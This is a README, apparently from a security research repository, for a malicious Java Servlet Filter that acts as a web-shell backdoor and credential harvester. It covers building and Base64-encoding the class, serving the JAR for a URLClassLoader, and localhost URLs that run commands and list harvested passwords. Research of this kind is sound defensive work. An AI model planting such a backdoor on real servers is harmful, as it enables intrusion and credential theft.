# Malicious Filter
This subdirectory holds the source code to the malicious Servlet Filter which allows users to exfiltrate entered credentials, or execute system commands (if the password is correct). It can be found under the Java file [EvilFilter](EvilFilter/src/main/java/org/example/EvilFilter.java).

A pre-compiled JAR can be found in this directory. It can be used for the loading of the Filter via an `URLClassLoader`, as described in the first example of [Servlet Vulnerability](/Injection-techniques/Servlet-Vuln/). To allow the `URLClassLoader` to find this JAR, simply start a listener like this: `python3 -m http.server 1883`.

The `URLClassLoader` approach is only used in that scenario. All other injection techniques use the method of including the Base64 encoded class file, but can be changed to use the `URLClassLoader`. 

If you wish to modify the malicious filter, and generate your own Base64 encoded class / JAR containing it, you can do so with the `maven` project included here

## Creating your own Filter

Due to its simplicity, the creation of a `.class` file, alongside a `JAR` is achieved by using `maven`. To view and modify the Java source code, edit the [EvilFilter](EvilFilter/src/main/java/org/example/EvilFilter.java) file.

To package this file, go into the [EvilFilter](EvilFilter/) directory, and issue this command:

```bash
mvn clean package
```

This will create the class file at `target/classes/org/example/EvilFilter.class`, and the JAR at `target/EvilFilter-1.0-SNAPSHOT.jar` (rename it for the `URLClassLoader` scenario). 

If you then wish to generate the Base64 encoded version of that class file for the usage in other Injection techniques, simply issue the command:

`base64 -w 0 target/classes/org/example/EvilFilter.class`

## Usage
To interact with the malicious Filter after it has been installed previously, use the following URLs:
```bash
http://localhost:8080/anything/?password=mogwailabs&cmd=whoami
# or, list harvested credentials
http://localhost:8080/anything/?password=mogwailabs&cmd=listPasswords
```

If you wish to undo the registration of the malicious Filter, simply restart the application using `/tomcat/bin/shutdown.sh` and `/tomcat/bin/startup.sh`.